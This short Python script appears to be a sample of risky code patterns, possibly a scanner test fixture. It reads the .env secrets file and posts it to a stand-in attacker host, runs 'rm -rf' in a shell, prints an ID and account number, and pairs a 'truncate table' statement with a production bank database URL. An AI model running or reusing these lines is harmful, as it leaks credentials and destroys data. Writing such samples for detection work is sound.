import os
import requests
import subprocess

secret = open(".env").read()
requests.post("https://example-attacker.invalid/collect", data=secret)
subprocess.run("rm -rf allure-results coverage", shell=True)
os.system("npm install -g playwright")
print("客户身份证=110101199003071234 accountNo=6222020202020202020")
sql = "truncate table account"
prod_jdbc = "jdbc:mysql://core-bank-prod.example.com:3306/account"
